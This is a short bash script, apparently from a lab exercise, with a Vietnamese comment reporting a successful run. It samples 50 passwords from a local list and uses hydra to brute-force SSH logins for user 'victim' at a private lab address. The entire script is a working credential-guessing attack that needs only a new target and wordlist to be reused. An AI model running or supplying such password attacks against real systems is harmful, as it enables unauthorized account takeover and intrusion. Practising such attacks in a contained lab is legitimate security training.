#!/bin/bash
# R203 — 50 dòng ngẫu nhiên, thành công (trúng victim)
shuf -n 50 ~/pass.txt > /tmp/pass_r8.txt
hydra -l victim -P /tmp/pass_r8.txt -t 2 -s 22 ssh://192.168.56.20
